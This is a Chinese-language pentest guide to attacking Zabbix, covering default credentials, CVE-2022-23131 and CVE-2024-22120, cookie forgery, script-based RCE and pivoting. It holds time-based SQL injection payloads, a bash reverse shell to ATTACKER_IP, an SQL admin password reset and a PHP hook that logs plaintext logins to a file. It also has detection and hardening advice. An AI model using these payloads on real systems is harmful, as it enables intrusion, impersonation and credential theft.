---
attack_surface:
  - 认证/授权绕过
  - 注入类
  - 配置缺陷
impact:
  - 远程代码执行
  - 权限提升
  - 身份伪造
  - 信息泄露
risk_level: 高
prerequisites:
  - Zabbix 组件架构（前端、server/trapper、agent）
  - HTTP Cookie 与 Base64/JSON 编解码
  - SQL 时间盲注原理
related_techniques:
  - saml
  - session-forgery
  - time-based-sqli
  - command-injection
  - ssh-port-forwarding
difficulty: 高级
tools:
  - pwntools
  - requests
  - CVE-2024-22120-RCE
---

# Zabbix — 监控平台攻击面与漏洞利用

> 关联文档：[SAML Attacks](../../External%20Identity%20Management/SAML%20Attacks/README.md) · [SQL Injection](../../User%20input/Search/SQL%20Injection/README.md) · [Command Injection](../../User%20input/Reflected%20Values/Command%20Injection/README.md) · [Cookies Hacking](../../User%20input/HTTP%20Headers/Cookies%20Hacking/README.md) · [Login Bypass](../../User%20input/Bypasses/Login%20Bypass/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

Zabbix 是开源的监控平台，由 Web 前端（通常部署在 Apache 或 Nginx 之后）、常监听 TCP/10051 的 server/trapper，以及常监听 TCP/10050 的 agent 组成。

攻击链通常从 Web 前端进入：用默认凭据 `Admin`/`zabbix` 登录，或利用 guest 访问与未签名会话字段（CVE-2022-23131，需启用 SAML）取得会话；随后通过发往 10051 的 `request=command` 消息在 `clientip` 中注入，触发 CVE-2024-22120 时间盲注，逐字符泄露全局 `session_key` 与管理员 `sessionid`，离线伪造 `zbx_session` Cookie 后以 Admin 身份登录；拿到管理端后再借全局脚本执行系统命令，最后通过登录 Hook 收集凭据或经 SSH 端口转发进入内网。

本文特有的名词：`zbx_session` 是前端会话 Cookie；在受影响版本与公开 PoC 中，其内容为 Base64 编码的紧凑 JSON，包含 `sessionid`、`serverCheckResult`、`serverCheckTime`、`sign` 等字段；发往 10051 的消息通常以 `ZBXD\x01` 为魔数，后跟 8 字节小端长度和 UTF-8 JSON 体；`session_key` 是服务端用于签名会话的全局密钥；Global scripts 是可在前端配置、在指定组件上执行命令的脚本机制，其 **Execute on** 决定命令在何处运行。

## 1.1 攻击面

Zabbix 评估中常见的三个入口：

- **Web UI**：HTTP(S) 虚拟主机，例如 `zabbix.example.tld`；Apache 包的默认路径为 `/zabbix`，Nginx 包位于根路径 `/`。
- **Zabbix server/trapper**：10051/tcp，消息通常使用 `ZBXD\x01` 框架包裹 JSON。<sup>[5]</sup>
- **Zabbix agent**：10050/tcp。

对应的攻击面：

| 攻击面 | 说明 |
|---|---|
| 登录入口 | 默认超级用户 `Admin`/`zabbix`；guest 用户可被管理员启用 |
| 会话 Cookie | 受影响版本只校验 `sessionid` 的签名，其余字段可被客户端控制；已知 `session_key` 与有效管理员 `sessionid` 可离线伪造 Cookie<sup>[1][2]</sup> |
| Server 命令接口 | 10051 的 `request=command` 触发脚本执行并写入审计日志，`clientip` 未净化导致时间盲注（CVE-2024-22120）<sup>[3][4]</sup> |
| 全局脚本 | 管理员可配置脚本在 agent、proxy 或 server 上执行命令，受 `AllowKey`、`EnableRemoteCommands`、`EnableGlobalScripts` 等配置约束<sup>[1][6]</sup> |
| 主机文件系统 | 已有写权限时可向 `index.php` 植入登录 Hook，收集明文凭据<sup>[1]</sup> |
| SSH 与内网 | 密钥认证与 TCP 转发被接受时，可把仅回环服务暴露到攻击机<sup>[1]</sup> |

## 1.2 分类依据

本文按**入口组件**与**所需权限**分层：Web 前端负责认证与会话，10051 server 负责命令与审计，受监控组件与主机负责命令执行，SSH 负责向内的横向移动。由此得到以下分类：

| 分类 | 代表问题 | 入口 | 最低前置 | 对应章节 |
|---|---|---|---|---|
| 认证/授权绕过 | 默认凭据、guest 访问 | Web 登录 | 凭据未修改或 guest 被启用 | 0x03 |
| 认证/授权绕过 | 未签名客户端会话字段（CVE-2022-23131） | `zbx_session` + `index_sso.php` | SAML 已启用、受影响版本 | 0x04 |
| 身份伪造 | 离线伪造 `zbx_session` | Web Cookie | 已知 `session_key` 与有效管理员 `sessionid` | 0x05 |
| 注入类 | CVE-2024-22120 时间盲注 | 10051 `request=command` | 认证会话、可访问 host、获授权 script | 0x06 |
| 配置缺陷/权限提升 | 全局脚本执行命令 | Web 管理端 | 管理员、组件允许执行、脚本已授权 | 0x07 |
| 信息泄露 | 表单登录 Hook | 主机文件系统 | Web 服务器可写 | 0x08 |
| 横向移动 | SSH 本地端口转发 | SSH | 密钥认证与 TCP 转发可用 | 0x09 |

CVE-2022-23131 与 CVE-2024-22120 分别落在会话信任链与 Server 审计日志两个不同层面；前者不需要签名密钥即可注入字段，后者需要先有可用会话，再以时间侧信道读取密钥材料。两者的共同终点都是伪造管理员 Cookie，因此 Cookie 结构单独成章。

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

| 组件 | 默认位置/端口 | 识别特征 |
|---|---|---|
| Web 前端 | 80/443；Apache 包在 `/zabbix`，Nginx 包在 `/` | 登录页；会话 Cookie 名为 `zbx_session` |
| Zabbix server/trapper | 10051/tcp | JSON 消息位于 `ZBXD\x01` 框架内<sup>[5]</sup> |
| Zabbix agent | 10050/tcp | 被监控主机上的 agent 服务 |

前端识别与版本判断要点：

- 默认超级用户为 `Admin`，默认口令为 `zabbix`；文档建议首次登录后修改，因此未改密的安装可能仍接受该组合。<sup>[7]</sup>
- 连续 5 次登录失败后前端暂停 30 秒，登录响应的时间特征可用来确认该行为。<sup>[7]</sup>
- 版本判断应结合各漏洞的受影响与修复版本区间（见 2.2 与 0x06）。`zbx_session` 的字段、规范化方式与签名算法随版本变化，利用前需对照实际部署的前端代码确认。<sup>[1][2]</sup>
- 登录后页面页脚会显示 Zabbix 版本；[1] 的靶机环境即以此确认版本，再结合 2.2 的受影响区间判断。<sup>[1]</sup>

## 2.2 前置条件与限制

| 技术 | 前置条件 | 限制与失败场景 |
|---|---|---|
| 默认凭据 | 管理员未修改默认口令 `Admin`/`zabbix`<sup>[7]</sup> | 连续 5 次失败后暂停 30 秒，影响口令尝试节奏 |
| Guest 访问 | `guest` 被管理员移出 `Disabled` 组<sup>[8]</sup> | 默认禁用；默认无对象权限，可见范围取决于管理员加入的用户组 |
| CVE-2022-23131 | 旧版前端（≤5.4.8、≤5.0.18、≤4.0.36）；SAML 已启用（非默认）<sup>[9]</sup> | 修复版本 6.0.0beta2、5.4.9、5.0.19、4.0.37 不再受影响 |
| 伪造 `zbx_session` | 已取得全局 `session_key` 与仍有效的管理员 `sessionid`<sup>[1][2]</sup> | 会话失效或前端版本不同可能需要不同结构 |
| CVE-2024-22120 | 认证会话、用户可访问的 host、用户获授权执行的 script<sup>[3][4]</sup> | 受影响 6.0.0–6.0.27、6.4.0–6.4.12、7.0.0alpha1–7.0.0beta1；script 未授权时不会产生审计行，时序攻击失效 |
| 脚本执行 RCE | 管理员；可创建/运行全局脚本；**Execute on** 目标可执行命令；组件允许执行<sup>[1][6]</sup> | agent 需 `AllowKey=system.run[...]`；proxy 需设置 `EnableRemoteCommands=1`；Zabbix 7.0 新装默认 `EnableGlobalScripts=0` |
| 登录 Hook | Web 服务器上的文件写权限<sup>[1]</sup> | 文件路径与登录代码随包和版本不同；属入侵后技术 |
| SSH 端口转发 | 账号接受 SSH 密钥认证与 TCP 转发<sup>[1]</sup> | `nologin`、`AllowTcpForwarding`、`DisableForwarding`、`PermitOpen`、密钥限制、PAM 策略均可能阻断 |

# 0x03 默认凭据与 Guest 访问

## 3.1 默认凭据与 Guest 登录

### 3.1.1 机制

- 前端位置取决于安装包：Apache 包在 `http://<server>/zabbix`，Nginx 包在 `http://<server>/`。<sup>[7]</sup>
- 默认超级用户为 `Admin`，口令为 `zabbix`；官方文档建议首次登录后修改，未修改的安装可能仍接受默认口令。<sup>[7]</sup>
- 连续 5 次登录失败后，前端暂停 30 秒。<sup>[7]</sup>
- 内置 `guest` 用户默认禁用；管理员将其移出 `Disabled` 组后，任何人都能以 `guest` 登录并打开监控页面。`guest` 默认没有 Zabbix 对象权限，能看到的对象取决于管理员加入的用户组。<sup>[8]</sup>

### 3.1.2 怎么用

1. 打开前端：Apache 包用 `http://<server>/zabbix`，Nginx 包用 `http://<server>/`。
2. 以 `Admin` / `zabbix` 尝试登录；若安装后未改密，可直接进入管理端。
3. 若 `guest` 已被启用，以 `guest` 登录，检查监控页面与被授予的用户组权限。

默认凭据与登录限制的绕过思路可参见 [Login Bypass](../../User%20input/Bypasses/Login%20Bypass/README.md)。

### 3.1.3 条件与失败场景

- 默认口令只在管理员未修改时有效；文档建议首次登录后修改，因此不能假定所有安装都可登录。<sup>[7]</sup>
- 连续 5 次失败触发 30 秒暂停，自动化口令尝试需计入该延迟。<sup>[7]</sup>
- `guest` 默认禁用；即使启用，默认也没有对象权限，实际可见内容取决于用户组。<sup>[8]</sup>

# 0x04 未签名客户端会话字段 — CVE-2022-23131

## 4.1 未签名会话字段利用

### 4.1.1 机制

在受影响的前端版本中，解码后的 `zbx_session` 字段会被载入 `$_SESSION`，但 `sign` 字段只在前端提取 `sessionid` 时校验。因此，读取其他会话键的代码会拿到攻击者控制的数据，即使攻击者没有签名密钥。<sup>[9]</sup>

例如，旧版前端的 `index_sso.php` 会根据会话中的 `saml_data['username_attribute']` 登录用户，而不检查签名。当 SAML 已启用（默认未启用）时，可以解码 Cookie、加入 `"saml_data":{"username_attribute":"Admin"}`、重新编码并请求 `index_sso.php`，从而以 `Admin` 登录。这就是 CVE-2022-23131；受影响的是 5.4.8、5.0.18、4.0.36 及更早版本，修复版本为 6.0.0beta2、5.4.9、5.0.19、4.0.37。<sup>[9]</sup>

### 4.1.2 怎么用

1. 确认目标前端为受影响版本，且 SAML 已启用（非默认配置）。
2. 解码当前 `zbx_session` 的 Base64 内容，得到 JSON。
3. 在 JSON 中加入 `"saml_data":{"username_attribute":"Admin"}`，重新编码为 Base64。
4. 将新值写入 `zbx_session` Cookie，请求 `index_sso.php`；受影响前端会以 `Admin` 身份建立会话。

代码审计时，应查找其他未调用 `checkSign()` 就被信任的会话键。取得会话后，可继续 0x07 的脚本执行链。

SAML 断言与会话字段的通用攻击面参见 [SAML Attacks](../../External%20Identity%20Management/SAML%20Attacks/README.md)。

### 4.1.3 条件与失败场景

- SAML 必须已启用；它是非默认配置。<sup>[9]</sup>
- 仅影响 5.4.8、5.0.18、4.0.36 及更早且未校验 `saml_data` 签名的旧版前端；修复版本会拒绝该注入。
- 其他会话键是否可注入取决于目标版本代码；需确认对应的读取路径没有 `checkSign()`。<sup>[9]</sup>

# 0x05 zbx_session Cookie 结构与离线伪造

## 5.1 Cookie 结构与签名计算

### 5.1.1 机制

公开研究记录的受影响版本计算流程如下：<sup>[1][2]</sup>

- data JSON：`{"sessionid":"<32-hex>","serverCheckResult":true,"serverCheckTime":<unix_ts>}`
- sign：对去掉 `sign` 后的 JSON 串做 HMAC-SHA256，输出十六进制字符串（64 字符）；JSON 用紧凑分隔符，键序必须与 Cookie 中实际键序一致（PoC 为 `sessionid` → `serverCheckResult` → `serverCheckTime`，并非按键名排序）。
- 最终 Cookie：`Base64(JSON_with_sign)`

如果取得对应的全局 `session_key` 和一个仍然有效的管理员 `sessionid`，该格式可用于离线伪造管理员 Cookie。不同前端版本或已失效的会话可能需要不同结构，字段、规范化与签名算法应以实际版本为准。<sup>[1][2]</sup>

Cookie 编解码的通用方法参见 [Cookies Hacking](../../User%20input/HTTP%20Headers/Cookies%20Hacking/README.md)。

### 5.1.2 怎么用

1. 取得 32 位十六进制的全局 `session_key`（来自 `config.session_key`）。
2. 取得目标管理员账号当前有效的 32 位十六进制 `sessionid`。
3. 按上述公式计算 `sign`，把 `sign` 并入 JSON 后再做 Base64 编码。
4. 将结果写入 `zbx_session` Cookie，请求 `GET /zabbix.php?action=dashboard.view` 验证管理员权限。

`session_key` 与管理员的 `sessionid` 可通过 0x06 的时间盲注获取；若已有其他读取路径，也可直接构造。

### 5.1.3 条件与失败场景

- 必须同时具备 `session_key` 与仍有效的管理员 `sessionid`；会话失效后伪造值不再被接受。
- 不同前端版本的 JSON 字段、键序、紧凑分隔符与 `sign` 的拼接位置可能不同；以部署代码为准。<sup>[1][2]</sup>
- Base64 与 URL 编码的处理需与前端读取逻辑一致，否则 Cookie 不会被正确解析。

# 0x06 CVE-2024-22120 — 审计日志时间盲注

## 6.1 审计日志时间盲注利用

### 6.1.1 机制

受影响版本（公开记录）：

- 6.0.0–6.0.27、6.4.0–6.4.12，以及 7.0.0alpha1 至 7.0.0beta1 的 7.0 预发布版。厂商工单记录修复版本为 6.0.28rc1、6.4.13rc1 与 7.0.0beta2。<sup>[3][4]</sup>

漏洞摘要：

- 当已配置的脚本执行被记录进 Zabbix server 审计日志时，`clientip` 值未经必要净化就进入 SQL 语句，形成时间盲注。<sup>[3][4]</sup>
- 厂商的复现使用发往 10051 的构造 `command` 请求，并需要认证会话、用户可访问的 host，以及用户获准运行的 script。Zabbix 的 CVSS 评估把前置条件定为高权限，NVD 则评为低权限；应实测目标安装的角色、host 与 script 权限，而不是假定任一分类适用。<sup>[3][4]</sup>

时间盲注的一般判定方法参见 [SQL Injection](../../User%20input/Search/SQL%20Injection/README.md)。

### 6.1.2 怎么用

#### 步骤 1 — 在 clientip 注入并触发审计写入

连接 TCP/10051，发送 Zabbix 框架消息，`request="command"`，并带上 `sid`、`hostid`、`scriptid`，把 `clientip` 设为会被服务端拼接并求值的 SQL 表达式。

最小消息（JSON 体）字段：

```json
{
  "request": "command",
  "sid": "<low-priv-sessionid>",
  "scriptid": "1",
  "clientip": "' + (SQL_PAYLOAD) + '",
  "hostid": "10084"
}
```

对这些版本，完整线格式为 `ZBXD\x01`，后跟 8 字节小端 payload 长度和 UTF-8 JSON 体；可用 pwntools 或 socket 客户端构造。<sup>[5]</sup>

#### 步骤 2 — 条件 sleep 逐字符泄露密钥

使用条件表达式，按响应耗时逐字符泄露十六进制密钥。以下表达式针对参考实验与 PoC 使用的 MySQL 兼容 schema；数据库和版本不同时需调整函数与 schema 名：<sup>[1][2]</sup>

- 从 `config` 泄露全局 `session_key`：

```sql
(select CASE WHEN (ascii(substr((select session_key from config),{pos},1))={ord}) THEN sleep({T_TRUE}) ELSE sleep({T_FALSE}) END)
```

- 从 `sessions` 泄露候选管理员会话 ID（`userid=1` 的假设仅适用于实验环境）：

```sql
(select CASE WHEN (ascii(substr((select sessionid from sessions where userid=1 limit 1),{pos},1))={ord}) THEN sleep({T_TRUE}) ELSE sleep({T_FALSE}) END)
```

注意事项：

- 字符集：32 个十六进制字符 `[0-9a-f]`。
- `T_TRUE` 应远大于 `T_FALSE`（例如 10 与 1），并按每次尝试的实际耗时判断。
- 确认 `scriptid` 对当前用户确实获授权；否则不会产生审计行，时序也不会生效。

#### 步骤 3 — 伪造 Admin Cookie

按 0x05 描述的 Cookie 格式，在取得以下两项后：

- `session_key`：来自 `config.session_key` 的 32 位十六进制字符串。
- `admin_sessionid`：目标管理员账号当前的 32 位十六进制会话标识。

计算：

- `sign = HMAC_SHA256(key=session_key, data=json.dumps({"sessionid": sessionid, "serverCheckResult": true, "serverCheckTime": now}, separators=(',', ':'))).hexdigest()`
- 注意：`json.dumps` 的键序要与最终 Cookie 中除 `sign` 外的键序一致；PoC 按 `sessionid`、`serverCheckResult`、`serverCheckTime` 插入，未按键名排序，签名输出为 64 个十六进制字符。
- `zbx_session = Base64(JSON_with_sign)`

将 `zbx_session` Cookie 设为该值，并请求 `GET /zabbix.php?action=dashboard.view` 验证管理员访问。

### 6.1.3 条件与失败场景

- `sessionid`：从已认证用户的 `zbx_session` Cookie 解码取得（版本使用上述 JSON 格式时）。只有 guest 访问已启用且 guest 确实获得具备所需权限的会话时，guest 标识才可用。
- `hostid`：从 **Monitoring → Hosts** 等前端请求获取可访问的 host 标识。`10084` 是实验环境示例，不是通用默认值。
- `scriptid`：通过菜单或前端请求确认当前用户可见的脚本。`1`、`2`、`3` 均为实验环境值；授权取决于脚本的用户组、主机组、主机访问要求与作用域。<sup>[6]</sup>
- 上述 SQL 表达式针对 MySQL 兼容 schema；目标为其他数据库时需替换 `sleep`、`substr`、`ascii` 等函数及 schema 名。<sup>[1][2]</sup>
- 时序攻击较慢；已恢复的管理员会话只应在仍然有效时缓存。
- `scriptid` 未授权时不产生审计行，时间侧信道不会工作。
- 发往 10051 的 JSON 必须带 `ZBXD\x01` 头与小端长度，否则消息不会被按预期解析。<sup>[5]</sup>

# 0x07 脚本执行 RCE（拿到 Admin 后）

## 7.1 全局脚本执行命令

### 7.1.1 机制

仅拿到管理端访问权并不保证能执行操作系统命令。用户必须能创建或运行适用的全局脚本，脚本的 **Execute on** 目标必须会执行命令，且相应组件必须允许执行。agent 执行通常需要合适的 `AllowKey=system.run[...]`；proxy 执行需要 `EnableRemoteCommands=1`；Zabbix 7.0 新装默认把 server 端全局脚本的 `EnableGlobalScripts` 设为 `0`。满足这些前置条件后，脚本执行可在被监控系统上获得代码执行，Linux 上通常以 `zabbix` 账号运行。<sup>[1][6]</sup>

### 7.1.2 怎么用

- 快速确认当前用户上下文：运行 `id`。
- 反弹 shell 示例：

```bash
bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1'
```

TTY 升级（Linux）：

```bash
script /dev/null -c bash
# background with Ctrl+Z, then on attacker terminal:
stty raw -echo; fg
reset
```

在参考实验中，直接访问数据库还可把管理员账号 `Admin` 的口令重置为 `zabbix`（对应下述 bcrypt 值）；登录时用户名用 `Admin`（区分大小写）：

```sql
UPDATE users SET passwd='$2a$10$ZXIvHAEP2ZM.dLXTm6uPHOMVlARXX7cqjbhM6Fn0cANzkCQBWpMrS' WHERE username='Admin';
```

命令执行与反弹 shell 的通用技巧参见 [Command Injection](../../User%20input/Reflected%20Values/Command%20Injection/README.md)。

### 7.1.3 条件与失败场景

- 必须存在可创建或运行的全局脚本，且 **Execute on** 指向会执行命令的目标。
- agent 需配置 `AllowKey=system.run[...]`；proxy 需设置 `EnableRemoteCommands=1`；Zabbix 7.0 新装默认 `EnableGlobalScripts=0`，需显式启用。<sup>[1][6]</sup>
- 直接改库替换口令是破坏性、依赖 schema 的后渗透技术：先备份受影响行，核对用户名列与账号，并预期 MFA 或外部认证仍是额外屏障。条件允许时，优先通过受支持的管理流程创建临时的、可审计的恢复账号。

# 0x08 登录 Hook 凭据捕获（后渗透）

## 8.1 表单登录 Hook

### 8.1.1 机制

如果已经能在 Web 服务器上写文件，可在 `/usr/share/zabbix/index.php` 的表单登录分支附近临时加入记录代码，把每次登录的用户名与口令追加写入 `/dev/shm/creds.txt`。这是侵入式的后渗透凭据捕获技术：只能在明确授权下使用，保护输出，并在测试后立即恢复原文件。<sup>[1]</sup>

### 8.1.2 怎么用

PHP 片段：

```php
// login via form
if (hasRequest('enter') && CWebUser::login(getRequest('name', ZBX_GUEST_USER), getRequest('password', ''))) {
  $user = $_POST['name'] ?? '??';
  $password = $_POST['password'] ?? '??';
  $f = fopen('/dev/shm/creds.txt','a+'); fputs($f, "$user:$password\n"); fclose($f);
  CSessionHelper::set('sessionid', CWebUser::$data['sessionid']);
}
```

用户正常登录后，读取 `/dev/shm/creds.txt`，然后移除 Hook。

### 8.1.3 条件与失败场景

- 需要 Web 服务器上的文件写权限；无写权限时无法植入。
- 文件路径与登录代码随安装包和版本不同，`/usr/share/zabbix/index.php` 只是参考环境中的位置。
- 属于入侵后技术，必须取得明确授权；输出含明文凭据，测试后应立即恢复原文件并保护/清理输出。

# 0x09 SSH 端口转发与内部服务横向

## 9.1 SSH 本地端口转发

### 9.1.1 机制

当被攻陷账号接受 SSH 密钥认证与 TCP 转发时，使用 `-N -L` 可以把仅监听回环的服务（例如 8111 上的 CI/CD）转发到攻击机，即使该账号并不打算用于交互式 shell。<sup>[1]</sup>

`/usr/sbin/nologin` shell、`AllowTcpForwarding`、`DisableForwarding`、`PermitOpen`、密钥限制或 PAM 策略都可能阻断该路径，因此应先核实 SSH 策略，而不是假定可用。<sup>[1]</sup>

### 9.1.2 怎么用

```bash
ssh -i key user@host -N -L 8111:127.0.0.1:8111
```

更多隧道模式参见 Tunneling and Port Forwarding 专题（待建）。

如果内网服务是 CI 服务器，应单独识别，并同时检查用户编辑或运行构建的权限，以及所选构建 agent 的操作系统账号。对 TeamCity 而言，构建步骤以 agent 账号运行（[JetBrains 安全说明](https://www.jetbrains.com/help/teamcity/security-notes.html)）；仅有回环监听、服务器登录或高权限服务进程，并不等于可控构建以 root 运行。构建权限边界的维护版指南见 [HackTricks Cloud — TeamCity Security](https://github.com/HackTricks-wiki/hacktricks-cloud/blob/master/src/pentesting-ci-cd/teamcity-security/README.md)。

### 9.1.3 条件与失败场景

- `nologin` shell、`AllowTcpForwarding`、`DisableForwarding`、`PermitOpen`、密钥限制与 PAM 策略都可能阻止转发，需实测确认。<sup>[1]</sup>
- 即使能访问 CI 服务，也不代表能控制以高权限运行的构建；要区分服务器进程、登录账号与构建 agent 账号的权限边界。

# 0x0A 防御与工具

## A.1 检测

- **版本核查**：对照 CVE-2024-22120 的受影响区间（6.0.0–6.0.27、6.4.0–6.4.12、7.0.0alpha1–7.0.0beta1）与 CVE-2022-23131 的修复版本（6.0.0beta2、5.4.9、5.0.19、4.0.37），确认前端与 server 的实际版本。<sup>[3][4][9]</sup>
- **会话代码审计**：检查前端是否存在未调用 `checkSign()` 就信任的会话键；确认 SAML 是否启用，以及启用时 `saml_data` 的读取路径是否校验签名。<sup>[9]</sup>
- **权限审计**：确认 `guest` 是否仍处于 `Disabled` 组；核对每个角色可用的 `scriptid`，以及全局脚本的 **Execute on** 与授权范围。<sup>[6][8]</sup>
- **登录与审计日志监控**：连续 5 次失败登录后的 30 秒暂停可作为登录异常信号<sup>[7]</sup>；server 审计日志会记录脚本执行<sup>[3][4]</sup>，可结合异常的 `clientip` 值与频繁的 10051 `command` 请求排查。

## A.2 加固

- 首次登录后立即修改默认 `Admin`/`zabbix` 口令；保持 `guest` 禁用，或仅授予最小必要权限。<sup>[7][8]</sup>
- 升级到修复版本：CVE-2024-22120 升到 6.0.28rc1、6.4.13rc1、7.0.0beta2 及以上；CVE-2022-23131 升到 6.0.0beta2、5.4.9、5.0.19、4.0.37 及以上。<sup>[3][4][9]</sup>
- 限制全局脚本：仅授予必要角色；收紧 **Execute on**；按需配置 `AllowKey=system.run[...]`、`EnableRemoteCommands` 与 `EnableGlobalScripts`。<sup>[1][6]</sup>
- 保护 `session_key` 与会话存储：修复未签名会话字段，确保所有客户端可控键都经过签名校验；参考 SonarSource 对不安全会话存储的分析。<sup>[9]</sup>
- 监控并校验 Web 根目录下 `index.php` 等登录文件的完整性，及时移除任何登录 Hook。<sup>[1]</sup>
- 通过 SSH 策略收紧转发能力：按需设置 `AllowTcpForwarding`、`DisableForwarding`、`PermitOpen`、密钥限制与 PAM。<sup>[1]</sup>
- 管理员口令变更优先走受支持的管理流程，保留审计记录并启用 MFA；直接改库仅作为最后手段。<sup>[1]</sup>

## A.3 工具

| 工具 | 用途 | 依赖/参数 |
|---|---|---|
| CVE-2024-22120-RCE 公开 PoC（参考文献 [2]） | 自动化爆破 `session_key` 与管理员 `sessionid`，并伪造 Cookie | 需要 pwntools 与 requests；上游参数为 `--ip`（UI 的 FQDN）、`--port 10051`、`--sid`（低权会话）、`--hostid`；`--admin-sid` 不是上游 [2] 的参数，而是 [1] 对脚本的本地改动，用于跳过爆破<sup>[1][2]</sup> |
| pwntools / requests | 自行构造 `ZBXD\x01` 框架消息、计算 HMAC 与 Base64 | 用于自定义利用脚本 |

## 参考资料

- [1] HTB Watcher — Zabbix CVE-2024-22120 to Admin/RCE and TeamCity root pivot（0xdf，2025-10-09）— [原文](https://0xdf.gitlab.io/2025/10/09/htb-watcher.html)
- [2] CVE-2024-22120-RCE toolkit（PoC 脚本）— [GitHub](https://github.com/W01fh4cker/CVE-2024-22120-RCE)
- [3] Zabbix ZBX-24505 — Time Based SQL Injection in Zabbix Server Audit Log — [ZBX-24505](https://support.zabbix.com/browse/ZBX-24505)
- [4] NVD — CVE-2024-22120 — [NVD](https://nvd.nist.gov/vuln/detail/CVE-2024-22120)
- [5] Zabbix protocol header documentation — [Zabbix 7.4 文档](https://www.zabbix.com/documentation/7.4/en/manual/appendix/protocols/header_datalen)
- [6] Zabbix documentation — Global scripts — [Zabbix 文档](https://www.zabbix.com/documentation/current/en/manual/web_interface/frontend_sections/alerts/scripts)
- [7] Zabbix documentation — Login and configuring user — [Zabbix 7.4 文档](https://www.zabbix.com/documentation/7.4/en/manual/quickstart/login)
- [8] Zabbix documentation — Configuring a user — [Zabbix 文档](https://www.zabbix.com/documentation/current/en/manual/config/users_and_usergroups/user)
- [9] SonarSource — Zabbix, a case study of unsafe session storage — [SonarSource](https://www.sonarsource.com/blog/zabbix-case-study-of-unsafe-session-storage/)